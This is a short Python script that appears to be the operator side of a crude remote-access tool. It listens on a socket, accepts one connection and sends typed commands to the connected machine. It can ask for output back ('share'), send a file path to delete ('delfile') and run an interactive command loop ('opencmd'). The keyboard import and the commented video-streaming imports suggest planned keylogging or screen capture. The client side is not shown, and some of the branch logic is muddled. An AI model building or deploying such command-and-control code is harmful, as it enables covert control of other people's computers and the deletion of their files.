import socket 
#from vidstream import StreamingServer
import keyboard
import os 
import subprocess 
from time import sleep
#import cv2
s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
ip = '127.0.0.1'
port = 8080
s.bind((ip,port))
s.listen(1)
client,addr = s.accept()
while True:
    
   cmd = input("#$sudo-")


   client.send(cmd.encode())
   #cmd1= input("enter the cmd command")
   #lient.send(cmd1.encode())
   
   

   if cmd == "share":
      output = client.recv(1024).decode('utf-8')
      print(output)
   

   
   
   if cmd == "delfile":
       pat = input("enter the path that u have to removed :  ")
       client.send(pat.encode())
        




   if cmd == "opencmd":
    while True:
        path = input("Enter path: ")
        
        client.sendall(path.encode())
        output = client.recv(1024).decode()
        print("Sent output:", output)
   
        if path == "echo":
           pat = input("enter the path that u have to removed :  ")
           client.sendall(pat.encode())
           if pat == "echo":
           
              pa = input("enter ")
              client.send(pa.encode())
        
             

             
       


        

   